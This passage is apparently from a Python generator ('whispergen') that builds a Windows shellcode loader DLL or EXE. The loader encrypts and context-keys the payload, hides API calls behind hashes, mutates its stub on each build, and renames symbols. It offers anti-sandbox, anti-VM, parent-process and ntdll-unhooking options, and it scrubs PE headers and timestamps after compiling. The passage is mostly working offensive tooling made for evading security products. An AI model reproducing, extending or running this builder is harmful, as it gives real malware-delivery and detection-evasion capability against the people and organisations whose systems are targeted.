            fail(f"-o: '{args.out}' exists and is not a directory")
        if args.out.is_dir() and any(args.out.iterdir()):
            fail(f"{'-o' if out_given else 'the default output directory'}: '{args.out}' exists and is not empty (remove it, or pass -o DIR)")


def generate(args, argv=()) -> dict:
    rng = random.Random(args.seed)
    # --seed makes the whole build reproducible, key material included; without it the key is a CSPRNG draw
    key = bytes.fromhex(args.key) if args.key else (rng.randbytes(32) if args.seed is not None else secrets.token_bytes(32))
    hash_seed = args.hash_seed if args.hash_seed is not None else rng.getrandbits(32)
    targets, excludes = split_list(args.target), split_list(args.exclude)
    encrypt = not args.no_encrypt
    context_keyed = 1 if targets and not args.no_context_key and encrypt else 0
    alg = rng.choice(HASH_ALGS) if args.hash_algo == "random" else args.hash_algo

    plain = args.payload if args.shellcode else PLACEHOLDER          # read by validate()
    enc_len = (len(plain) + 15) & ~15 if encrypt else len(plain)
    # Random padding + fresh mask/IVs/roles: the same .bin never produces the same binary twice
    padded = plain + rng.randbytes(enc_len - len(plain)) if encrypt else plain
    mask = rng.randbytes(32)
    iv, msg_iv = rng.randbytes(16), rng.randbytes(16)
    str_mask = rng.randrange(1, 256)
    role_writer, role_flipper = rng.sample(range(1 << 32), 2)
    exports = args.exports or (["Execute"] if not args.exe else [])
    stub = build_stub(rng, not args.no_stub_mutate, len(plain))

    # Every per-build hash is seeded; a hash with a zero high word would be taken for an ordinal by GetProcAddressH
    api_hashes = [(n, api_hash(n, hash_seed, alg)) for n in API_NAMES]
    module_hashes = [(n, name_hash(n, hash_seed, alg)) for n in MODULE_NAMES]
    while any(h >> 16 == 0 for _, h in api_hashes + module_hashes):
        hash_seed = (hash_seed + 1) & 0xFFFFFFFF           # counted up, not XORed: an XOR with a constant has period 2
        api_hashes = [(n, api_hash(n, hash_seed, alg)) for n in API_NAMES]
        module_hashes = [(n, name_hash(n, hash_seed, alg)) for n in MODULE_NAMES]
    if args.hash_seed is not None and hash_seed != args.hash_seed:
        print(f"[i] hash seed adjusted to 0x{hash_seed:08X} (zero high word)")

    candidates = ORIGINAL_CANDIDATES if args.no_addr_random else \
        [rng.randrange(0x10000000, 0x80000000) & ~0xFFFF] + rng.sample(ORIGINAL_CANDIDATES[1:], 18)

    enc_key = hashlib.sha256(key + targets[0].upper().encode("utf-16-le")).digest() if context_keyed else key
    is_dll = not args.exe
    vm_blob = b"".join(s.encode() + b"\x00" for s in VM_VENDOR_STRINGS)
    d = dict(
        seed=args.seed, argv=list(argv), key=key, hash_seed=hash_seed, hash_alg=alg, plain=plain, enc_key=enc_key, preset=args.preset,
        api_hashes=api_hashes, module_hashes=module_hashes,
        targets=targets, excludes=excludes, context_keyed=context_keyed, interactive=int(args.interactive),
        placeholder=int(not args.shellcode), payload_len=len(plain), enc_len=enc_len, payload_crc=crc32b(plain), encrypt=int(encrypt),
        secret=key, mask=mask, shares=bytes(a ^ b for a, b in zip(key, mask)), iv=iv, msg_iv=msg_iv,
        enc_payload=aes256_cbc_encrypt(enc_key, iv, padded) if encrypt else padded,
        str_mask=str_mask, vm_vendor_blob=bytes(b ^ str_mask for b in vm_blob),
        role_writer=role_writer, role_flipper=role_flipper, exports=exports,
        rundll32_hash=name_hash("rundll32.exe", hash_seed, alg),
        stub=stub, stub_size=len(stub["bytes"]), stub_data_off=stub["data_off"], stub_entry_off=stub["entry_off"],
        stub_imm64_off=stub["imm64_off"], tail_pad=stub["tail_pad"],
        candidates=candidates,
        debug=int(args.debug), anti_sandbox=int(args.anti_sandbox), no_vm=int(args.anti_vm), anti_parent=int(args.anti_parent),
        parents=args.parents, unhook_ntdll=int(args.unhook_ntdll), autostart=int(args.autostart and is_dll),
        harden_children=int(not args.no_harden), tnc_timeout_ms=args.timeout, sleep_base_ms=args.sleep_base,
        wipe_headers=int(not args.no_wipe_headers), page_order_random=int(not args.no_page_order),
        chunk_random=int(not args.no_chunk_random), is_dll=int(is_dll), gui=int(args.exe and not args.console),
        sleep_ms=tuple(ms * 1000 for ms in args.sleep), chunk_delay_ms=args.chunk_delay, flip_delay_ms=args.flip_delay,
        os_build=args.os_build, notbefore_ft=args.notbefore, killdate_ft=args.killdate,
        min_uptime=args.min_uptime, min_cpus=args.min_cpus, min_ram_gb=args.min_ram_gb,
        min_disk_gb=args.min_disk_gb, min_procs=args.min_procs,
        format="dll" if is_dll else "exe", exe_base=args.exe_base,
        file_name=f"{args.exe_base}.{'dll' if is_dll else 'exe'}",
    )
    return d


def write_outputs(args, d: dict) -> Path:
    """Write Generated.h/.c + Makefile + README.generated.md (in place, or into a project copy with the rename
    map applied last) and return the project directory. Everything is written as bytes: text mode would turn every
    newline into os.linesep, so a generation on Windows would differ from the same one on Linux, where the
    copied sources keep their LF."""
    if args.in_place:
        proj, root = WL_DIR, REPO
        rename = {}
    else:
        out = args.out
        out.mkdir(parents=True, exist_ok=True)
        proj, root = copy_project(out), out
        vcx = proj / "WhisperLoader.vcxproj"
        text = vcx.read_bytes().decode("utf-8-sig")
        vcx.write_bytes(patch_vcproj(text, args.exe_base, d["is_dll"] == 1, args.debug, d["gui"]).encode("utf-8-sig"))
    (proj / "Generated.h").write_bytes(render_header(d).encode("utf-8"))
    (proj / "Generated.c").write_bytes(render_source(d).encode("utf-8"))
    (root / "Makefile").write_bytes(render_makefile(d).encode("utf-8"))

    rename = {}
    if args.rename:
        files = {p: p.read_text(encoding="utf-8", errors="surrogateescape") for p in sorted(proj.iterdir()) if p.suffix in EMIT_SUFFIXES}
        exports = set(d["exports"])
        taken = set().union(*(set(re.findall(r"[A-Za-z_]\w*", t)) for t in files.values())) | exports
        rename = build_rename_map(collect_symbols(files), random.Random(args.seed), taken)
        if exports & set(rename):
            raise Usage(f"--exports: '{next(iter(exports & set(rename)))}' collides with a template symbol")
        for p, t in apply_rename(files, rename).items():
            p.write_bytes(t.encode("utf-8", "surrogateescape"))
    d["rename"] = rename
    (root / "README.generated.md").write_bytes(render_readme(args, d, d["argv"], rename).encode("utf-8"))
    return proj


def print_summary(args, d: dict, proj: Path) -> None:
    s = d["stub"]
    print(f"[+] whispergen {__version__}")
    print(f"    preset          : {d['preset'] or '(none)'}")
    print(f"    seed            : {'0x%016X' % d['seed'] if d['seed'] is not None else '(random)'}")
    print(f"    hash algorithm  : {d['hash_alg']}  (seed 0x{d['hash_seed']:08X})")
    print(f"    key             : {d['key'].hex()}")
    what = "placeholder (ret), no --shellcode" if d["placeholder"] else f"{d['payload_len']} bytes plain"
    print(f"    payload         : {what}, {d['enc_len']} {'encrypted' if d['encrypt'] else 'raw, --no-encrypt'} (crc32b 0x{d['payload_crc']:08X})")
    print(f"    format          : {format_label(d)}")
    if d["is_dll"]:
        print(f"    exports         : {', '.join(d['exports'])}")
    print(f"    stub            : {s['bytes'].__len__()} bytes (data@{s['data_off']}, entry@{s['entry_off']}, imm64@{s['imm64_off']}, tail pad {d['tail_pad']})")
    print(f"    switches        : hardened-children={d['harden_children']} tnc-timeout={d['tnc_timeout_ms']}ms sleep-base={d['sleep_base_ms']}ms autostart={d['autostart']}")
    print(f"    helper modules  : " + (", ".join(n for n, v in (("--anti-vm", d["no_vm"]), ("--anti-parent", d["anti_parent"]),
                                                          ("--anti-sandbox", d["anti_sandbox"]), ("--unhook-ntdll", d["unhook_ntdll"])) if v) or "none"))
    if d["anti_parent"]:
        print(f"    expected parents: {', '.join(d['parents'])}")
    print(f"    behaviour       : target={d['targets'] or 'any'} exclude={d['excludes'] or 'none'} context-keyed={d['context_keyed']} "
          f"interactive={d['interactive']} "
          f"sleep={d['sleep_ms'][0]}-{d['sleep_ms'][1]}ms chunk-delay={d['chunk_delay_ms'][0]}-{d['chunk_delay_ms'][1]}ms "
          f"flip-delay={d['flip_delay_ms'][0]}-{d['flip_delay_ms'][1]}ms os-build={d['os_build']} "
          f"notbefore={d['notbefore_ft']} killdate={d['killdate_ft']}")
    print(f"    heuristic       : anti-sandbox={d['anti_sandbox']} uptime>={d['min_uptime']}min cpus>={d['min_cpus']} "
          f"ram>={d['min_ram_gb']}GiB disk>={d['min_disk_gb']}GiB procs>={d['min_procs']}")
    print(f"    static          : debug={d['debug']} rename={len(d['rename']) or 'off'} symbols wipe-headers={d['wipe_headers']} "
          f"page-order-random={d['page_order_random']} chunk-random={d['chunk_random']} addr-random={not args.no_addr_random} "
          f"stub-mutate={not args.no_stub_mutate}")
    root = REPO if args.in_place else args.out
    print(f"    output          : {proj}")
    print(f"    build           : make -C {root} CC={args.cc}  ->  {root / d['file_name']}   (Windows: msbuild -> "
          f"{root / 'x64' / 'Release' / d['file_name']})")


def run_build(args, d: dict, out: Path, rng: random.Random) -> None:
    """Windows (or an msbuild on PATH): msbuild on the copied solution. Otherwise the generated Makefile with the mingw-w64 cross compiler."""
    msbuild = shutil.which("msbuild")
    if os.name == "nt" or msbuild:
        if not msbuild:
            print("[!] msbuild not found", file=sys.stderr)
            sys.exit(3)
        cmd = [msbuild, str(out / "WhisperLoader.sln"), "/t:Rebuild", "/p:Configuration=Release", "/p:Platform=x64", "/m", "/nologo", "/v:minimal"]
        pe = out / "x64" / "Release" / d["file_name"]
    else:
        if not shutil.which(args.cc):
            print(f"[!] {args.cc} not found: install the mingw-w64 cross compiler "
                  f"(Fedora: sudo dnf install mingw64-gcc, Debian/Ubuntu: sudo apt install gcc-mingw-w64-x86-64), or build by hand:",
                  file=sys.stderr)
            print(f"    make -C {out} CC={args.cc}", file=sys.stderr)
            sys.exit(3)
        if not shutil.which("make"):
            print("[!] make not found: install GNU make (Fedora: sudo dnf install make, Debian/Ubuntu: sudo apt install make), "
                  "or open WhisperLoader.sln in Visual Studio", file=sys.stderr)
            sys.exit(3)
        cmd = ["make", "-C", str(out), f"CC={args.cc}"]
        pe = out / d["file_name"]

    try:
        r = subprocess.run(cmd, capture_output=True, text=True)
    except OSError as e:
        print(f"[!] cannot run {cmd[0]}: {e.strerror}", file=sys.stderr)
        sys.exit(3)
    if r.returncode:
        print(f"[!] {cmd[0]} failed (exit {r.returncode}); last log lines:", file=sys.stderr)
        for line in (r.stdout + r.stderr).splitlines()[-40:]:
            print("    " + line, file=sys.stderr)
        sys.exit(3)

    if not args.no_clean_pe:
        try:
            info = clean_pe(pe, rng)
        except (ScrubError, OSError) as e:
            print(f"[!] PE scrub failed: {e}", file=sys.stderr)
            sys.exit(4)
        print(f"[+] PE scrubbed: Rich header {'present, removed' if info['rich'] else 'absent'}, timestamp 0x{info['timestamp']:08X}, "
              f"{info['debug']} debug entr{'y' if info['debug'] == 1 else 'ies'}, the checksum cleared{', the resource timestamp cleared' if info['resource'] else ''}")
    print(f"[+] {pe}  sha256 {sha256_file(pe)}")


PRESETS = {
    # the unhardened reference: deterministic, nothing random, nothing checked, raw payload
    "baseline": dict(seed=0, key="00" * 32, hash_seed="00000000", no_encrypt=True, no_stub_mutate=True, no_addr_random=True,
                     no_page_order=True, no_chunk_random=True, no_wipe_headers=True, anti_sandbox=False, anti_vm=False,
                     anti_parent=False, unhook_ntdll=False, rename=False, sleep_base=0, sleep="0", chunk_delay="0", flip_delay="0"),
    # every helper module except --anti-vm, plus the clock-acceleration sleep (the hypervisor bit is also set on
    # physical machines that expose the Hyper-V interface)
    "hardened": dict(anti_sandbox=True, anti_parent=True, unhook_ntdll=True, rename=True, sleep_base=3000, sleep="3-8",
                     no_stub_mutate=False, no_addr_random=False, no_page_order=False, no_chunk_random=False,
                     no_wipe_headers=False, no_encrypt=False, hash_seed=None, hash_algo="random"),
}


def parse_args(argv):
    """argparse plus the presets: an explicit flag always wins over its preset value."""
    parser = build_parser()
    args = parser.parse_args(argv)
    if args.preset:
        parser.set_defaults(**PRESETS[args.preset])
        args = parser.parse_args(argv)
    return parser, args


def main(argv=None) -> int:
    argv = sys.argv[1:] if argv is None else list(argv)
    parser, args = parse_args(argv)
    try:
        validate(args, parser)
    except Usage as e:
        parser.error(str(e))
    rng = random.Random(args.seed)
    if args.selftest:
        ok, report = selftest()
        print("\n".join(report))
        print("[+] selftest PASS" if ok else "[!] selftest FAIL")
        return 0 if ok else 1
    if args.pe:
        try:
            info = clean_pe(Path(args.pe), rng)
        except (ScrubError, OSError) as e:
            print(f"[!] PE scrub failed: {e}", file=sys.stderr)
            return 4
        print(f"[+] {args.pe}: Rich header {'present, removed' if info['rich'] else 'absent'}, timestamp 0x{info['timestamp']:08X}, "
              f"{info['debug']} debug entr{'y' if info['debug'] == 1 else 'ies'}, the checksum cleared{', the resource timestamp cleared' if info['resource'] else ''}")
        return 0
    ok, report = selftest()                                 # never generate from a failing cipher / hash
    if not ok:
        print("\n".join(report), file=sys.stderr)
        print("[!] selftest FAIL - nothing generated", file=sys.stderr)
        return 1
    fresh = not args.in_place and not args.out.exists()     # a directory this run created is taken away again when writing fails
    d = generate(args, argv)
    try:
        proj = write_outputs(args, d)
    except Usage as e:                                   # e.g. an --exports name that collides with a template symbol
        if fresh:
            shutil.rmtree(args.out, ignore_errors=True)
        parser.error(str(e))
    except OSError as e:
        if fresh:
            shutil.rmtree(args.out, ignore_errors=True)
        print(f"[!] cannot write the project: {e}", file=sys.stderr)
        return 5
    print_summary(args, d, proj)
    if args.build:
        run_build(args, d, REPO if args.in_place else args.out, rng)
    return 0


if __name__ == "__main__":
    sys.exit(main())
